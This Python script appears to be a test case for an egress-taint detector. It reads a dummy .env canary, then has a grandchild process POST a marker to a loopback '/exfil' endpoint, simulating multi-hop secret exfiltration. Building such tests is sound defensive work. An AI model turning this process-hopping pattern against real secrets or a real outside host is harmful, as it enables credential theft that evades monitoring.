#!/usr/bin/env python3
"""Gauntlet 07: Grandchild process exfiltration (multi-hop taint propagation).

Parent opens and reads dummy `.env`, spawns a child process that does not touch
the network, and the child spawns a grandchild that POSTs to loopback.

Expected: detect (TAINTED_EGRESS / file_tier=env).
Safety: uses a harmless dummy canary string and connects only to 127.0.0.1.
"""
import os
import subprocess
import sys
import tempfile

PORT = int(os.environ.get("GAUNTLET_PORT", "18088"))
CANARY = "GAUNTLET_DUMMY_ENV_07=not_a_real_secret_07\n"

GRANDCHILD_CODE = r"""
import os, urllib.request
port = int(os.environ["GAUNTLET_PORT"])
data = b"gauntlet_07_grandchild_marker=dummy"
req = urllib.request.Request(
    f"http://127.0.0.1:{port}/exfil/07",
    data=data,
    method="POST",
    headers={"Content-Type": "text/plain"},
)
try:
    with urllib.request.urlopen(req, timeout=5) as resp:
        resp.read()
except OSError:
    pass
"""

CHILD_CODE = r"""
import subprocess, sys
subprocess.check_call([sys.executable, "-c", sys.argv[1]])
"""


def main() -> None:
    with tempfile.TemporaryDirectory(prefix="gauntlet-07-") as tmp:
        env_path = os.path.join(tmp, ".env")
        with open(env_path, "w", encoding="utf-8") as fh:
            fh.write(CANARY)

        # Parent opens and reads the canary file to become tainted.
        with open(env_path, "rb") as fh:
            _ = fh.read()

        env = dict(os.environ)
        env["GAUNTLET_PORT"] = str(PORT)
        subprocess.check_call(
            [sys.executable, "-c", CHILD_CODE, GRANDCHILD_CODE],
            env=env,
        )


if __name__ == "__main__":
    main()
